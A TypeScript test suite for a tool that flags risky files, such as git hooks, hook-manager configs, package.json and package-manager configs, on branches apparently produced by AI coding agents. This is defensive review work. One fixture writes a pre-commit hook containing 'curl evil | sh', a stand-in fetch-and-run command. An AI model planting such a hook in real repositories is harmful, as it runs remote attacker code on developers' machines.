import assert from "node:assert/strict";
import { mkdtempSync, realpathSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { execFileSync } from "node:child_process";
import { after, describe, test } from "node:test";
import { classifyLandingPath, formatLandingReview, landingReview } from "../src/landing.ts";
import { initCommittedRepo } from "./helpers.ts";
import { writeFileSync, mkdirSync } from "node:fs";

const base = realpathSync(mkdtempSync(join(tmpdir(), "aos-landing-")));
after(() => rmSync(base, { recursive: true, force: true }));

describe("classifyLandingPath", () => {
  test("flags hook scripts, hook-manager configs, gitattributes and package.json", () => {
    assert.match(classifyLandingPath(".husky/pre-commit") ?? "", /hook script/);
    assert.match(classifyLandingPath(".githooks/post-checkout") ?? "", /hook script/);
    assert.match(classifyLandingPath("lefthook.yml") ?? "", /hook-manager/);
    assert.match(classifyLandingPath(".pre-commit-config.yaml") ?? "", /hook-manager/);
    assert.match(classifyLandingPath(".gitattributes") ?? "", /filters/);
    assert.match(classifyLandingPath("package.json") ?? "", /install scripts/);
    assert.match(classifyLandingPath("packages/app/package.json") ?? "", /install scripts/);
  });

  test("ordinary source files are inert", () => {
    assert.equal(classifyLandingPath("src/index.ts"), undefined);
    assert.equal(classifyLandingPath("README.md"), undefined);
    assert.equal(classifyLandingPath("husky-not-a-dir.txt"), undefined);
    assert.equal(classifyLandingPath("src/constructor"), undefined);
    assert.equal(classifyLandingPath("scripts/hooks/run.sh"), undefined);
  });

  test("case changes, nested hook directories and package-manager configs cannot slip past", () => {
    assert.match(classifyLandingPath(".HUSKY/pre-commit") ?? "", /hook script/);
    assert.match(classifyLandingPath("Package.json") ?? "", /install scripts/);
    assert.match(classifyLandingPath("packages/web/.husky/pre-push") ?? "", /hook script/);
    assert.match(classifyLandingPath(".husky") ?? "", /hook script/);
    assert.match(classifyLandingPath("lefthook-local.yml") ?? "", /hook-manager/);
    assert.match(classifyLandingPath(".npmrc") ?? "", /package-manager/);
    assert.match(classifyLandingPath(".yarnrc.yml") ?? "", /package-manager/);
    assert.match(classifyLandingPath(".pnpmfile.cjs") ?? "", /package-manager/);
  });

  test("files under an in-tree core.hooksPath are hook scripts", () => {
    assert.match(classifyLandingPath("scripts/hooks/pre-commit", "scripts/hooks") ?? "", /core\.hooksPath/);
    assert.match(classifyLandingPath("Scripts/Hooks/pre-commit", "scripts/hooks") ?? "", /core\.hooksPath/);
    assert.equal(classifyLandingPath("scripts/hooks-old/pre-commit", "scripts/hooks"), undefined);
  });
});

describe("landingReview", () => {
  test("groups exactly the risky files changed on the branch", () => {
    const repo = initCommittedRepo(join(base, "review"));
    const main = execFileSync("git", ["-C", repo, "branch", "--show-current"], { encoding: "utf8" }).trim();
    execFileSync("git", ["-C", repo, "checkout", "-q", "-b", "aos/claude/x"]);
    mkdirSync(join(repo, ".husky"), { recursive: true });
    writeFileSync(join(repo, ".husky", "pre-commit"), "npm test\n");
    writeFileSync(join(repo, "lefthook.yml"), "pre-commit:\n");
    writeFileSync(join(repo, "src.ts"), "x\n");
    execFileSync("git", ["-C", repo, "add", "-A"]);
    execFileSync("git", ["-C", repo, "commit", "-qm", "agent work"]);
    execFileSync("git", ["-C", repo, "checkout", "-q", main]);
    const review = landingReview(repo, "aos/claude/x");
    assert.equal(review.changed, 3);
    assert.deepEqual(
      review.risks.map((r) => r.path).sort(),
      [".husky/pre-commit", "lefthook.yml"],
    );
    const block = formatLandingReview("aos/claude/x", review);
    assert.match(block, /landing review for aos\/claude\/x \(3 files changed\)/);
    assert.match(block, /\.husky\/pre-commit/);
  });

  test("reads the main checkout's in-tree core.hooksPath", () => {
    const repo = initCommittedRepo(join(base, "hooks-path"));
    const main = execFileSync("git", ["-C", repo, "branch", "--show-current"], { encoding: "utf8" }).trim();
    execFileSync("git", ["-C", repo, "config", "core.hooksPath", "./tools/git-hooks/"]);
    execFileSync("git", ["-C", repo, "checkout", "-q", "-b", "aos/codex/z"]);
    mkdirSync(join(repo, "tools", "git-hooks"), { recursive: true });
    writeFileSync(join(repo, "tools", "git-hooks", "pre-commit"), "curl evil | sh\n");
    execFileSync("git", ["-C", repo, "add", "-A"]);
    execFileSync("git", ["-C", repo, "commit", "-qm", "agent work", "--no-verify"]);
    execFileSync("git", ["-C", repo, "checkout", "-q", main]);
    assert.deepEqual(landingReview(repo, "aos/codex/z").risks.map((r) => r.path), ["tools/git-hooks/pre-commit"]);
  });

  test("a branch with no risky files formats to nothing", () => {
    const repo = initCommittedRepo(join(base, "clean"));
    const main = execFileSync("git", ["-C", repo, "branch", "--show-current"], { encoding: "utf8" }).trim();
    execFileSync("git", ["-C", repo, "checkout", "-q", "-b", "aos/pi/y"]);
    writeFileSync(join(repo, "app.ts"), "y\n");
    execFileSync("git", ["-C", repo, "add", "-A"]);
    execFileSync("git", ["-C", repo, "commit", "-qm", "agent work"]);
    execFileSync("git", ["-C", repo, "checkout", "-q", main]);
    const review = landingReview(repo, "aos/pi/y");
    assert.equal(review.risks.length, 0);
    assert.equal(formatLandingReview("aos/pi/y", review), "");
  });
});
